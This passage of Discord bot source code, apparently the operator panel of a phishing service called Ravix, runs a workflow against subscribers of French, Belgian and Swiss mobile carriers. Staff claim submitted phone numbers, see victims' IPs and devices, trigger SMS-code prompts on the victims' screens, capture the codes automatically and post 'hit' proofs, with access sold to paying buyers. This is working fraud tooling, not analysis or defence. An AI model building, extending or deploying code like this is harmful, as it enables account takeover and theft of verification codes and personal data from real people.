    .setColor(0xED4245)
    .setTimestamp();

  if (blacklist.length === 0) {
    embed.addFields({
      name: '✅ No Restrictions',
      value: 'The blacklist is currently empty. All visitors can access the site.'
    });

    const refreshRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId('refresh_banned')
        .setLabel('🔄 Refresh')
        .setStyle(ButtonStyle.Secondary)
    );
    return { embeds: [embed], components: [refreshRow] };
  }

  const preview = blacklist.slice(0, 15);
  const lines = preview.map((e, idx) => {
    const unixSec = Math.floor(new Date(e.createdAt).getTime() / 1000);
    const typeLabel = e.type === 'ip' ? '🌐 IP' : e.type === 'phone' ? '📱 Phone' : '👤 Snap';
    const displayVal = e.type === 'phone' ? formatPhoneDisplay(e.value) : e.value;
    return `**${idx + 1}.** [${typeLabel}] \`${displayVal}\`\n  └ *${e.reason || 'Banned'}* • <t:${unixSec}:R>`;
  });

  embed.addFields({
    name: `📋 Banned Entries (${preview.length}/${blacklist.length})`,
    value: lines.join('\n\n').substring(0, 1024),
    inline: false
  });

  if (blacklist.length > preview.length) {
    embed.setFooter({ text: `+${blacklist.length - preview.length} more entries • Use /unban <target> to unban specific entries` });
  } else {
    embed.setFooter({ text: 'Select an entry below to unban immediately' });
  }

  const rows = [];
  const selectOptions = preview.slice(0, 25).map(e => {
    const displayVal = e.type === 'phone' ? formatPhoneDisplay(e.value) : e.value;
    return new StringSelectMenuOptionBuilder()
      .setLabel(`Unban ${e.type.toUpperCase()}: ${displayVal}`.substring(0, 100))
      .setDescription((e.reason || 'Banned').substring(0, 100))
      .setValue(e.id);
  });

  const selectMenu = new StringSelectMenuBuilder()
    .setCustomId('unban_select')
    .setPlaceholder('🔓 Select an entry to unban...')
    .addOptions(selectOptions);

  rows.push(new ActionRowBuilder().addComponents(selectMenu));

  const actionRow = new ActionRowBuilder().addComponents(
    new ButtonBuilder()
      .setCustomId('refresh_banned')
      .setLabel('🔄 Refresh')
      .setStyle(ButtonStyle.Secondary)
  );
  rows.push(actionRow);

  return { embeds: [embed], components: rows };
}

client.once('clientReady', async () => {
  isBotReady = true;
  console.log(`[Discord Bot] Logged in as ${client.user.tag}!`);
  console.log(`[Discord Bot] General Staff Channel ID: ${STAFF_CHANNEL_ID || 'Not set'}`);
  console.log(`[Discord Bot] Orange Channel ID: ${ORANGE_CHANNEL_ID || 'Not set'}`);
  console.log(`[Discord Bot] SFR Channel ID: ${SFR_CHANNEL_ID || 'Not set'}`);
  console.log(`[Discord Bot] Bouygues Channel ID: ${BOUYGUES_CHANNEL_ID || 'Not set'}`);

  // Synchronize slash commands (/owner, /banned, /unban, /buyer, /check-time, /status, /claimlimit)
  try {
    const commandsList = [ownerSlashCommand, bannedSlashCommand, unbanSlashCommand, buyerSlashCommand, checkTimeSlashCommand, statusSlashCommand, claimLimitSlashCommand];
    await client.application.commands.set(commandsList);
    console.log('[Discord Bot] Slash commands (/owner, /banned, /unban, /buyer, /check-time, /status, /claimlimit) registered globally.');

    for (const guild of client.guilds.cache.values()) {
      await guild.commands.set(commandsList).catch(() => {});
    }
  } catch (err) {
    console.error('[Discord Bot] Error synchronizing slash commands:', err.message);
  }

  // Initialize Temporary Buyer Roles Watchdog
  initTempRoleEngine(client, OWNER_CHANNEL_ID || STAFF_CHANNEL_ID);

  // Initialize Dynamic Rich Presence
  setupBotPresence(client);
});

// Slash Command & Button Interaction Handler
client.on('interactionCreate', async (interaction) => {
  try {
  // 1. SLASH COMMANDS
  if (interaction.isChatInputCommand()) {
      // /check-time is public — everyone can use it. Every other command is owner-only.
      const isPublicCommand = interaction.commandName === 'check-time' || interaction.commandName === 'checktime';
      if (!isPublicCommand && interaction.user.id !== '1425875933088452770') {
        return interaction.reply({ content: '⛔ You are not authorized to use bot commands.', ephemeral: true }).catch(() => {});
      }
    if (interaction.commandName === 'owner') {
      const customHours = interaction.options.getInteger('custom_hours');
      const timeframeChoice = interaction.options.getString('timeframe');

      let tf = '24';
      if (customHours) {
        tf = String(customHours);
      } else if (timeframeChoice) {
        tf = timeframeChoice;
      }

      const payload = generateAllNumberDataPayload(tf);
      return interaction.reply(payload);
    }

    // /banned command
    if (interaction.commandName === 'banned') {
      if (!checkOwnerChannel(interaction)) return;
      return interaction.reply(buildBannedListPayload());
    }

    // /unban command
    if (interaction.commandName === 'unban') {
      if (!checkOwnerChannel(interaction)) return;
      const target = (interaction.options.getString('target') || interaction.options.getString('cible'))?.trim();
      const cleanTarget = target ? target.replace(/\D/g, '') : '';

      const idx = blacklist.findIndex(e =>
        e.value === target ||
        (e.type === 'phone' && cleanTarget && e.value === cleanTarget)
      );

      if (idx === -1) {
        return interaction.reply({
          content: `❌ No entry matching \`${target}\` was found in the blacklist.`,
          flags: MessageFlags.Ephemeral
        });
      }

      const removed = blacklist.splice(idx, 1)[0];
      persistBlacklist();

      if (removed.type === 'ip') {
        failedLoginAttempts.delete(removed.value);
      }

      return interaction.reply({
        content: `✅ **Success:** Entry **${removed.type.toUpperCase()}** \`${removed.value}\` has been unbanned. Site access is restored.`,
        flags: 0
      });
    }

    // /buyer command (temporary role management for buyers)
    if (interaction.commandName === 'buyer') {
      return handleBuyerCommand(interaction, OWNER_CHANNEL_ID || STAFF_CHANNEL_ID);
    }

    // /check-time command (buyers view remaining subscription time)
    if (interaction.commandName === 'check-time' || interaction.commandName === 'checktime') {
      return handleCheckTimeCommand(interaction);
    }

    // /status command (live presence modification)
    if (interaction.commandName === 'status') {
      return handleStatusCommand(interaction);
    }

    // /claimlimit command (enable or disable claiming limit per channel)
    if (interaction.commandName === 'claimlimit') {
      const isAuthorized =
        !interaction.memberPermissions ||
        interaction.memberPermissions.has(PermissionFlagsBits.ManageChannels) ||
        interaction.memberPermissions.has(PermissionFlagsBits.ManageGuild) ||
        interaction.memberPermissions.has(PermissionFlagsBits.Administrator) ||
        (OWNER_CHANNEL_ID && interaction.channelId === OWNER_CHANNEL_ID);

      if (!isAuthorized) {
        return interaction.reply({
          content: '⚠️ You need **Manage Channels** or **Administrator** permissions to configure claiming limits.',
          flags: MessageFlags.Ephemeral
        });
      }

      const action = interaction.options.getString('action');
      const targetChannel = interaction.options.getChannel('channel') || interaction.channel;
      const targetChannelId = String(targetChannel.id);

      if (action === 'status') {
        const isEnabled = isChannelLimitEnabled(targetChannelId);
        return interaction.reply({
          content:
            `📊 **Claim Limit Configuration**\n` +
            `• **Channel:** <#${targetChannelId}>\n` +
            `• **Status:** ${isEnabled ? '🟢 **ENABLED** (2-number cooldown + 30s unlock)' : '🔴 **DISABLED** (No cooldown / instant claiming)'}\n` +
            `• **Applies to:** Submissions dispatched in <#${targetChannelId}>.`,
          flags: MessageFlags.Ephemeral
        });
      }

      const isEnabled = (action === 'enable');
      channelLimits[targetChannelId] = isEnabled;
      persistChannelLimits();

      return interaction.reply({
        content:
          `✅ **Claim Limit Updated**\n` +
          `• **Channel:** <#${targetChannelId}>\n` +
          `• **New Setting:** ${isEnabled ? '🟢 **ENABLED** (Operators must wait for 2 numbers to be claimed by others, or 30s unlock)' : '🔴 **DISABLED** (No cooldown — operators can claim continuously)'}\n` +
          `• **Configured By:** <@${interaction.user.id}>`
      });
    }
  }

  // 1.5. SELECT MENUS
  if (interaction.isStringSelectMenu() && interaction.customId === 'unban_select') {
    if (!checkOwnerChannel(interaction)) return;
    const selectedId = interaction.values[0];
    const idx = blacklist.findIndex(e => e.id === selectedId);

    if (idx === -1) {
      return interaction.reply({
        content: '❌ This entry has already been unbanned or was not found.',
        flags: MessageFlags.Ephemeral
      });
    }

    const removed = blacklist.splice(idx, 1)[0];
    persistBlacklist();

    if (removed.type === 'ip') {
      failedLoginAttempts.delete(removed.value);
    }

    const updatedPayload = buildBannedListPayload();
    await interaction.update(updatedPayload);

    return interaction.followUp({
      content: `✅ **Unban Completed:** \`${removed.value}\` (${removed.type}) removed from blacklist successfully.`,
      flags: MessageFlags.Ephemeral
    });
  }

  // 2. BUTTONS
  if (!interaction.isButton()) return;

  // Handle legacy Free Access buttons gracefully
  if (interaction.customId.startsWith('freeaccess_')) {
    return interaction.reply({
      content: 'ℹ️ Free access supporter rewards are disabled. Subscriptions are exclusively available for paid buyers. Use `/check-time` to view your subscription.',
      ephemeral: true
    });
  }

  // Handle refresh banned list button
  if (interaction.customId === 'refresh_banned') {
    if (!checkOwnerChannel(interaction)) return;
    const updatedPayload = buildBannedListPayload();
    return interaction.update(updatedPayload);
  }

  // Handle owner timeframe filter buttons
  if (interaction.customId.startsWith('owner_tf_')) {
    const tf = interaction.customId.replace('owner_tf_', '');
    const payload = generateAllNumberDataPayload(tf);
    return interaction.update(payload);
  }

  // Handle owner export TXT button
  if (interaction.customId.startsWith('owner_export_')) {
    const tf = interaction.customId.replace('owner_export_', '');
    const buf = buildTxtDump(tf);
    const file = new AttachmentBuilder(buf, { name: `all_submission_data_${tf === 'all' ? 'all' : `${tf}h`}.txt` });

    return interaction.reply({
      content: `📁 **Complete Submission Data Report (${tf === 'all' ? 'All Time' : `${tf}h`})**:`,
      files: [file],
      flags: MessageFlags.Ephemeral
    });
  }

  // Dossier workflow buttons
  let action = '';
  let dossierId = '';

  if (interaction.customId.startsWith('confirm_reject_')) {
    action = 'confirm_reject';
    dossierId = interaction.customId.replace('confirm_reject_', '');
  } else if (interaction.customId.startsWith('confirm_bl_')) {
    action = 'confirm_bl';
    dossierId = interaction.customId.replace('confirm_bl_', '');
  } else if (interaction.customId.startsWith('cancel_action_')) {
    action = 'cancel_action';
    dossierId = interaction.customId.replace('cancel_action_', '');
  } else {
    const [act, ...rest] = interaction.customId.split('_');
    action = act;
    dossierId = rest.join('_');
  }

  const record = registrations.find(r => r.id === dossierId);

  if (!record) {
    return interaction.reply({
      content: '❌ Submission not found or expired.',
      flags: MessageFlags.Ephemeral
    });
  }

  const dialPrefix = record.country === 'BE' ? '+32 ' : record.country === 'CH' ? '+41 ' : '+33 ';
  const fullPhone = `${dialPrefix}${formatPhoneDisplay(record.phone, record.country)}`;
  const deviceName = parseDevice(record.userAgent);

  // STRICT CLAIMER LOCK: ONLY the person who claimed this number can send code or interact with buttons
  // Not even admins, owners, or managers can interact with another staff member's claimed dossier
  if (action !== 'claim') {
    if (record.claimedUserId && interaction.user.id !== record.claimedUserId) {
      return interaction.reply({
        content: `⛔ **Access Denied**: Only <@${record.claimedUserId}> (who claimed this number) can send code or interact with these buttons. Admins and managers cannot take over this claim.`,
        flags: MessageFlags.Ephemeral
      });
    }
  }

  // A. CLAIM BUTTON
  if (action === 'claim') {
    if (record.status !== 'waiting') {
      return interaction.reply({
        content: `⚠️ This submission has already been claimed by ${record.claimedBy || 'another staff member'}.`,
        flags: MessageFlags.Ephemeral
      });
    }

    const now = Date.now();
    const createdTime = new Date(record.createdAt || now).getTime();
    const ageMs = now - createdTime;
    const isExceeded30s = ageMs >= 30000;
    const targetChannelId = String(interaction.channelId || record.staffChannelId || '');
    const isLimitActive = isChannelLimitEnabled(targetChannelId);

    // Rate Limiting: If limit enabled for this channel, user who claimed must wait 2 numbers UNLESS 30s have elapsed
    if (isLimitActive && !isExceeded30s) {
      // Find the last 2 claimed numbers in this channel prior to this one
      const recentClaims = registrations
        .filter(r => {
          if (!r.claimedUserId || !r.claimedAt || r.id === record.id) return false;
          const rChan = String(r.staffChannelId || '');
          return rChan === targetChannelId || (!rChan && getChannelIdForOperator(r.operator, r.country) === targetChannelId);
        })
        .sort((a, b) => new Date(b.claimedAt).getTime() - new Date(a.claimedAt).getTime())
        .slice(0, 2);

      let numbersToWait = 0;
      if (recentClaims.length > 0 && recentClaims[0].claimedUserId === interaction.user.id) {
        numbersToWait = 2;
      } else if (recentClaims.length > 1 && recentClaims[1].claimedUserId === interaction.user.id) {
        numbersToWait = 1;
      }

      if (numbersToWait > 0) {
        const secondsRemaining = Math.max(1, Math.ceil((30000 - ageMs) / 1000));
        const unlockTimestamp = Math.floor((createdTime + 30000) / 1000);
        return interaction.reply({
          content:
            `<:kn_warn:1571518041773178962> **Claim Rate Limit Active for <#${targetChannelId}>**\n` +
            `• You must wait for **${numbersToWait} more number(s)** to be claimed in this channel before claiming another.\n` +
            `• **Free-for-all:** Unlocks for everyone <t:${unlockTimestamp}:R> (in ${secondsRemaining}s).`,
          flags: MessageFlags.Ephemeral
        });
      }
    }

    record.status = 'claimed';
    record.claimedBy = interaction.user.tag;
    record.claimedUserId = interaction.user.id;
    record.claimedAt = new Date().toISOString();
    record.staffUser = interaction.user;
    persistSubmissions();

    const countryName = record.country === 'BE' ? 'Belgium (BE)' : record.country === 'CH' ? 'Switzerland (CH)' : 'France (FR)';
    const carrierColor = getCarrierColor(record.operator);
    const orderTag = record.orderCode || `NL-${record.id.slice(-4).toUpperCase()}`;
    const createdTimestamp = Math.floor(new Date(record.createdAt || now).getTime() / 1000);
    const claimDuration = ((now - createdTime) / 1000).toFixed(2);

    const updatedStaffEmbed = new EmbedBuilder()
      .setAuthor({ name: 'Ravix Dispatch', iconURL: client.user.displayAvatarURL() })
      .setTitle(`🔒 ${record.operator} • Claimed \`[${orderTag}]\``)
      .setDescription(
        `• **Number Submission ID:** \`${orderTag}\`\n` +
        `• **Claimed By:** <@${interaction.user.id}>\n` +
        `• **Carrier:** \`${record.operator}\`\n` +
        `• **Region:** \`${countryName}\`\n\n` +
        `**RECEIVED** <t:${createdTimestamp}:R>\n\n` +
        `**Claim Duration**\n` +
        `┃ \`${claimDuration}s\`\n\n` +
        `> <a:kn_ok:1586774137823690793> Dossier locked to operator. Details unlocked in private thread.`
      )
      .setColor(0x3B82F6)
      .setFooter({ text: `Ravix Operations • Log Management` })
      .setTimestamp();

    const claimedRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`claimed_btn_${record.id}`)
        .setLabel(`Claimed by @${interaction.user.username} [${orderTag}]`)
        .setStyle(ButtonStyle.Secondary)
        .setDisabled(true)
    );

    await interaction.update({
      embeds: [updatedStaffEmbed],
      components: [claimedRow]
    }).catch(err => { if (err.code !== 10062) console.warn('[Claim Update Error]:', err.message); });

    try {
      let targetThread = null;
      let threadErrorReason = '';

      // 1. Primary: Create a PRIVATE Thread (visible ONLY to claimer + Administrators)
      try {
        if (interaction.channel && interaction.channel.threads) {
          targetThread = await interaction.channel.threads.create({
            name: `🔒 [${orderTag}] ${record.operator} - ${record.phone.slice(-4)}`.substring(0, 100),
            autoArchiveDuration: 1440,
            type: ChannelType.PrivateThread,
            invitable: false,
            reason: `Dossier ${orderTag} claimed by ${interaction.user.tag}`
          });
        }
      } catch (errPrivate) {
        threadErrorReason = errPrivate.message;
        console.warn('[Discord Bot] Private thread creation attempt failed:', errPrivate.message);
      }

      // 2. Fallback: If channel permissions disallow private threads, fallback to message thread
      if (!targetThread) {
        try {
          if (interaction.message && typeof interaction.message.startThread === 'function') {
            targetThread = await interaction.message.startThread({
              name: `📁 [${orderTag}] ${record.operator} - ${record.phone.slice(-4)}`.substring(0, 100),
              autoArchiveDuration: 1440,
              reason: `Dossier ${orderTag} claimed by ${interaction.user.tag}`
            });
          }
        } catch (errPublic) {
          threadErrorReason = errPublic.message;
          console.error('[Discord Bot] Public thread fallback error:', errPublic.message);
        }
      }

      if (targetThread) {
        record.threadId = targetThread.id;
        persistSubmissions();
        // Explicitly add the staff user who claimed it
        await targetThread.members.add(interaction.user.id).catch(() => {});

        // Explicitly grant the claimer permissions to chat and upload attachments in dossier threads
        try {
          if (interaction.channel && interaction.channel.permissionOverwrites) {
            await interaction.channel.permissionOverwrites.edit(interaction.user.id, {
              SendMessagesInThreads: true,
              AttachFiles: true,
              EmbedLinks: true,
              ReadMessageHistory: true,
              ViewChannel: true
            }, { reason: `Allow claimer ${interaction.user.tag} to chat and attach files in dossier thread` }).catch(() => {});
          }
        } catch (permErr) {
          console.warn('[Discord Bot] Permission overwrite error for claimer:', permErr.message);
        }

        // Attach direct link button to the private thread on the channel message
        if (targetThread.url) {
          try {
            const threadLinkRow = new ActionRowBuilder().addComponents(
              new ButtonBuilder()
                .setCustomId(`claimed_btn_${record.id}`)
                .setLabel(`🔒 Claimed by @${interaction.user.username} [${orderTag}]`)
                .setStyle(ButtonStyle.Secondary)
                .setDisabled(true),
              new ButtonBuilder()
                .setLabel('🔒 Open Private Thread')
                .setStyle(ButtonStyle.Link)
                .setURL(targetThread.url)
            );
            await interaction.editReply({ components: [threadLinkRow] }).catch(() => {});
          } catch (_) {}
        }

        // Auto-delete thread after 30 minutes of inactivity if neither approved nor completed
        setTimeout(async () => {
          try {
            const currentRec = registrations.find(r => r.id === record.id);
            if (currentRec && (currentRec.status === 'waiting' || currentRec.status === 'claimed' || currentRec.status === 'awaiting_code')) {
              const th = await client.channels.fetch(record.threadId).catch(() => null);
              if (th && th.isThread()) {
                await archiveThreadToAuditLog(th, record, 'Expired after 30 minutes of inactivity');
                await th.send('⏳ **Thread expired after 30 minutes of inactivity. Closing thread...**').catch(() => {});
                setTimeout(() => th.delete('Inactivity timeout (30m)').catch(() => {}), 3000);
              }
            }
          } catch (_) {}
        }, 30 * 60 * 1000);
      } else {
        console.warn(`[Discord Bot] Thread could not be created. Reason: ${threadErrorReason}`);
      }

      const carrierColor = getCarrierColor(record.operator);
      const dmEmbed = new EmbedBuilder()
        .setAuthor({ name: 'Ravix • Verification Terminal', iconURL: client.user.displayAvatarURL() })
        .setTitle(`📱 Client Verification Dossier [${orderTag}]`)
        .setDescription(
          `**Number Submission ID:** \`${orderTag}\`\n` +
          `**Client:** \`@${record.username}\`\n` +
          `**Claimed By:** <@${interaction.user.id}>\n\n` +
          '**Target Information (Click to copy)**\n' +
          `\`${record.phone}\`\n\n` +
          '**Session Specs**\n' +
          `• **Carrier:** \`${record.operator}\`\n` +
          `• **International Format:** \`${fullPhone}\`\n` +
          `• **Platform:** \`${deviceName}\`\n` +
          `• **Client IP:** \`${record.clientIp}\`\n\n` +
          '**Timeline & Performance**\n' +
          `• **Received:** <t:${createdTimestamp}:R>\n` +
          `• **Claim Duration:** \`${claimDuration}s\`\n\n` +
          '**Verification Instructions**\n' +
          '• Dispatch the SMS code to the client device.\n' +
          '• Press **4-Digit Code** or **6-Digit Code** below to trigger the prompt on their screen.\n' +
          '• You will receive their submitted code **AUTOMATICALLY** in this thread.\n' +
          '• Use **Copy Number** for quick clipboard access or **Blacklist** to ban malicious targets.'
        )
        .setColor(0x3B82F6)
        .setFooter({ text: `Ravix Verification • ${orderTag} • Auto-terminates after 30m inactivity` })
        .setTimestamp();

      const dmRow = new ActionRowBuilder().addComponents(
        new ButtonBuilder()
          .setCustomId(`code4_${record.id}`)
          .setLabel('4-Digit Code')
          .setStyle(ButtonStyle.Success),
        new ButtonBuilder()
          .setCustomId(`code6_${record.id}`)
          .setLabel('6-Digit Code')
          .setStyle(ButtonStyle.Primary),
        new ButtonBuilder()
          .setCustomId(`copynum_${record.id}`)
          .setLabel('Copy Number')
          .setStyle(ButtonStyle.Secondary),
        new ButtonBuilder()
          .setCustomId(`bl_${record.id}`)
          .setLabel('Blacklist')
          .setStyle(ButtonStyle.Danger),
        new ButtonBuilder()
          .setCustomId(`reject_${record.id}`)
          .setLabel('Close Dossier')
          .setStyle(ButtonStyle.Secondary)
      );

      // Post inside the thread if created, otherwise fallback to DM
      let targetMessage;
      if (targetThread) {
        targetMessage = await targetThread.send({
          content: `<@${interaction.user.id}> <a:kn_arrow:1586753373481345075> **Client dossier unlocked:**`,
          embeds: [dmEmbed],
          components: [dmRow]
        });
        record.threadMessage = targetMessage;
        record.dmMessage = targetMessage;

        await interaction.followUp({
          content: `<a:kn_ok:1586774137823690793> **Number claimed successfully:** \`${record.phone}\`\nThread: <#${targetThread.id}>`,
          flags: MessageFlags.Ephemeral
        });
      } else {
        targetMessage = await interaction.user.send({
          embeds: [dmEmbed],
          components: [dmRow]
        });
        record.dmMessage = targetMessage;

        await interaction.followUp({
          content: `<:kn_warn:1571518041773178962> Could not create thread (\`${threadErrorReason || 'unknown error'}\`). Dossier sent to your Direct Messages instead.`,
          flags: MessageFlags.Ephemeral
        });
      }
    } catch (dmErr) {
      console.error('[Discord Bot] Error creating thread/DM:', dmErr.message);
      await interaction.followUp({
        content: `<a:kn_no:1570154005605388368> Error opening dossier: ${dmErr.message}`,
        flags: MessageFlags.Ephemeral
      });
    }
    return;
  }

  // B. 4-DIGIT CODE SELECTION
  if (action === 'code4') {
    record.status = 'awaiting_code';
    record.codeLength = 4;
    persistSubmissions();

    await interaction.reply({
      content: '<:kn_timer:1586753713282752635> **Prompt dispatched to client (4-digit code). Waiting for user input...**',
      flags: 0
    });
    return;
  }

  // C. 6-DIGIT CODE SELECTION
  if (action === 'code6') {
    record.status = 'awaiting_code';
    record.codeLength = 6;
    persistSubmissions();

    await interaction.reply({
      content: '<:kn_timer:1586753713282752635> **Prompt dispatched to client (6-digit code). Waiting for user input...**',
      flags: 0
    });
    return;
  }

  // D. APPROVE SUBMISSION
  if (action === 'approve') {
    record.status = 'approved';
    record.approvedAt = new Date().toISOString();
    record.approvedBy = interaction.user.id;
    record.waitingForProof = true;
    persistSubmissions();

    const proofRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`publishproof_${record.id}`)
        .setLabel('📸 Publish Hit Proof')
        .setStyle(ButtonStyle.Success)
    );

    await interaction.reply({
      content:
        `<a:kn_ok:1586774137823690793> **Dossier approved successfully. Client notified of activation within 24h.**\n\n` +
        `<:sparkles:1586781160514654389> <@${interaction.user.id}> **Upload your hit proof screenshot here (it will auto-publish), or click the button below:**\n` +
        `*(This thread will close automatically after 30 minutes)*`,
      components: [proofRow],
      flags: 0
    });

    // Auto-delete thread after 30 minutes (giving time to upload proof and chat)
    if (record.threadId) {
      setTimeout(async () => {
        try {
          const thread = await client.channels.fetch(record.threadId).catch(() => null);
          if (thread && thread.isThread()) {
            await archiveThreadToAuditLog(thread, record, 'Order approved and 30-minute window completed');
            await thread.send('⏳ **The 30-minute window for this dossier has ended. Closing thread...**').catch(() => {});
            setTimeout(() => thread.delete('30m window elapsed').catch(() => {}), 3000);
          }
        } catch (_) {}
      }, 30 * 60 * 1000);
    }
    return;
  }

  // D2. MANUAL PUBLISH HIT PROOF BUTTON HANDLER
  if (action === 'publishproof') {
    let effectiveRecord = record;
    if (!effectiveRecord && interaction.channel && interaction.channel.name) {
      const nameMatch = (interaction.channel.name || '').match(/\[([A-Z0-9_-]+)\]/i);
      const orderTag = nameMatch ? nameMatch[1] : 'NL-HIT';
      let opName = 'MOBILE';
      const lowerName = interaction.channel.name.toLowerCase();
      if (lowerName.includes('orange')) opName = 'Orange';
      else if (lowerName.includes('sfr')) opName = 'SFR';
      else if (lowerName.includes('bouyg')) opName = 'Bouygues';

      effectiveRecord = {
        id: `fallback_${orderTag}`,
        orderCode: orderTag,
        operator: opName,
        phone: interaction.channel.name.replace(/\D/g, '').slice(-4) || 'XXXX',
        claimedUserId: interaction.user.id,
        claimedBy: interaction.user.tag,
        status: 'approved',
        waitingForProof: true,
        threadId: interaction.channelId,
        createdAt: new Date().toISOString()
      };
      registrations.push(effectiveRecord);
      persistSubmissions();
    }

    if (effectiveRecord && effectiveRecord.claimedUserId && interaction.user.id !== effectiveRecord.claimedUserId) {
      return interaction.reply({
        content: `⛔ **Access Denied**: Only <@${effectiveRecord.claimedUserId}> (who claimed this number) can publish hit proof for it. Admins and managers cannot take over.`,
        flags: MessageFlags.Ephemeral
      });
    }

    await interaction.deferReply({ flags: 0 });

    let imageAttachment = null;
    if (interaction.channel && typeof interaction.channel.messages?.fetch === 'function') {
      const msgs = await interaction.channel.messages.fetch({ limit: 50 }).catch(() => null);
      if (msgs) {
        // Find newest non-bot message with image attachment
        for (const m of msgs.values()) {
          if (!m.author.bot && m.attachments && m.attachments.size > 0) {
            const found = m.attachments.find(att => {
              const ct = String(att.contentType || '').toLowerCase();
              if (ct.startsWith('image/')) return true;
              const name = String(att.name || '').toLowerCase();
              if (/\.(png|jpe?g|webp|gif|heic|heif|bmp)$/i.test(name)) return true;
              const url = String(att.url || '').toLowerCase();
              if (/\.(png|jpe?g|webp|gif|heic|heif|bmp)(\?|$)/i.test(url)) return true;
              return false;
            }) || m.attachments.first();
            if (found) {
              imageAttachment = found;
              break;
            }
          }
        }
      }
    }

    if (!imageAttachment) {
      return interaction.editReply({
        content: '<:kn_warn:1571518041773178962> **No screenshot detected in this thread.** Please upload or paste your screenshot directly into this thread, then click **Publish Hit Proof**.'
      });
    }

    const PROOF_CHANNEL_ID = process.env.DISCORD_PROOF_CHANNEL_ID?.trim() || '1586414704513777664';
    const proofChannel = await client.channels.fetch(PROOF_CHANNEL_ID).catch(err => {
      console.error('[Hit Proof] Channel fetch error:', err.message);
      return null;
    });

    if (!proofChannel) {
      return interaction.editReply({
        content: `<:alert:1586775941219360880> Could not reach hit channel \`<#${PROOF_CHANNEL_ID}>\`. Please verify bot permissions.`
      });
    }

    const hitTimestamp = Math.floor(Date.now() / 1000);
    const rec = effectiveRecord || record;
    const claimerMention = rec.claimedUserId ? `<@${rec.claimedUserId}>` : `<@${interaction.user.id}>`;
    const refCode = rec.orderCode || rec.id;
    const carrierName = (rec.operator || 'Unknown').toUpperCase();

    const proofEmbed = new EmbedBuilder()
      .setTitle('<:moneybag:1586775532769640498> NEW HIT VALIDATED')
      .setColor(0x3B82F6)
      .setDescription(
        `┃ **Reference:** \`[${refCode}]\`\n\n` +
        `**Claimer:** ${claimerMention}\n\n` +
        `Hit validated at <t:${hitTimestamp}:F>`
      )
      .setFooter({ text: `Ravix Hit Engine • Reference: ${refCode}`, iconURL: client.user.displayAvatarURL() })
      .setTimestamp();

    const proofAttachment = new AttachmentBuilder(imageAttachment.url, { name: `hit_${refCode}.png` });
    proofEmbed.setImage(`attachment://hit_${refCode}.png`);

    try {
      await proofChannel.send({
        content: `<:sparkles:1586781160514654389> **NEW HIT VALIDATED FOR \`${carrierName}\`** \`[${refCode}]\``,
        embeds: [proofEmbed],
        files: [proofAttachment]
      });

      rec.proofUploaded = true;
      rec.proofUrl = imageAttachment.url;
      rec.proofAt = new Date().toISOString();
      persistSubmissions();

      await interaction.editReply({
        content: `<a:kn_ok:1586774137823690793> **Hit proof received and published to <#${PROOF_CHANNEL_ID}>!**\n<:sparkles:1586781160514654389> Thank you <@${interaction.user.id}>. *(This thread will automatically close and delete in 1 minute)*`
      });

      // Auto-delete thread 1 minute after proof upload
      setTimeout(async () => {
        try {
          const thread = await client.channels.fetch(interaction.channelId).catch(() => null);
          if (thread && thread.isThread()) {
            await archiveThreadToAuditLog(thread, rec, 'Hit proof validated via button (closed after 1m)');
            await thread.send('⏳ **Proof recorded. Closing and deleting thread now...**').catch(() => {});
            setTimeout(() => thread.delete('Hit proof submitted (1m closure)').catch(() => {}), 2000);
          }
        } catch (_) {}
      }, 60 * 1000);
    } catch (sendErr) {
      console.error('[Discord Bot] Error dispatching proof to channel:', sendErr.message);
      await interaction.editReply({
        content: `⚠️ **Failed to publish proof to <#${PROOF_CHANNEL_ID}>:** \`${sendErr.message}\`.`
      });
    }
    return;
  }

  // E. WRONG CODE - ASK RETRY
  if (action === 'wrongcode') {
    record.status = 'code_error';
    persistSubmissions();

    await interaction.reply({
      content: '<:kn_warn:1571518041773178962> **Code marked invalid. Client prompted to re-enter their SMS code on the page.**',
      flags: 0
    });
    return;
  }

  // F. REJECT SUBMISSION (CONFIRMATION PROMPT)
  if (action === 'reject') {
    const confirmRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`confirm_reject_${record.id}`)
        .setLabel('Confirm Rejection')
        .setStyle(ButtonStyle.Danger),
      new ButtonBuilder()
        .setCustomId(`cancel_action_${record.id}`)
        .setLabel('Cancel')
        .setStyle(ButtonStyle.Secondary)
    );

    await interaction.reply({
      content: `<:kn_warn:1571518041773178962> **Are you sure you want to reject this number?**\n• Number: \`${record.phone}\` (@${record.username})`,
      components: [confirmRow]
    });
    return;
  }

  // F2. CONFIRM REJECT -> AUTO-CLOSE IN 3 SECONDS
  if (action === 'confirm_reject') {
    record.status = 'rejected';
    record.rejectedAt = new Date().toISOString();
    persistSubmissions();

    await interaction.update({
      content: '<a:kn_no:1570154005605388368> **Order rejected.**\n*(Closing and deleting thread in 3 seconds...)*',
      components: []
    });

    if (record.threadId) {
      setTimeout(async () => {
        try {
          const thread = await client.channels.fetch(record.threadId).catch(() => null);
          if (thread && thread.isThread()) {
            await archiveThreadToAuditLog(thread, record, 'Dossier rejected by operator');
            await thread.delete('Dossier rejected');
          }
        } catch (delErr) {
          console.warn('[Discord Bot] Thread deletion error:', delErr.message);
        }
      }, 3000);
    }
    return;
  }

  // G. BLACKLIST SUBMITTER (CONFIRMATION PROMPT)
  if (action === 'bl') {
    const confirmRow = new ActionRowBuilder().addComponents(
      new ButtonBuilder()
        .setCustomId(`confirm_bl_${record.id}`)
        .setLabel('Confirm Blacklist')
        .setStyle(ButtonStyle.Danger),
      new ButtonBuilder()
        .setCustomId(`cancel_action_${record.id}`)
        .setLabel('Cancel')
        .setStyle(ButtonStyle.Secondary)
    );

    await interaction.reply({
      content: `<:kn_warn:1571518041773178962> **Are you sure you want to blacklist this client?**\n• Target: \`${record.phone}\` (@${record.username})\n• Client IP: \`${record.clientIp || 'Unknown'}\`\n*(Target will be banned permanently from website access)*`,
      components: [confirmRow]
    });
    return;
  }

  // G2. CONFIRM BLACKLIST -> AUTO-CLOSE IN 3 SECONDS
  if (action === 'confirm_bl') {
    const cleanPhone = record.phone;
    const cleanIp = record.clientIp;
    const cleanUser = record.username;

    // 1. Blacklist phone number and variants
    addToBlacklist({
      type: 'phone',
      value: cleanPhone,
      reason: `Blacklisted by @${interaction.user.username} (Discord)`,
      actor: interaction.user.username
    });

    const digits = String(cleanPhone).replace(/\D/g, '');
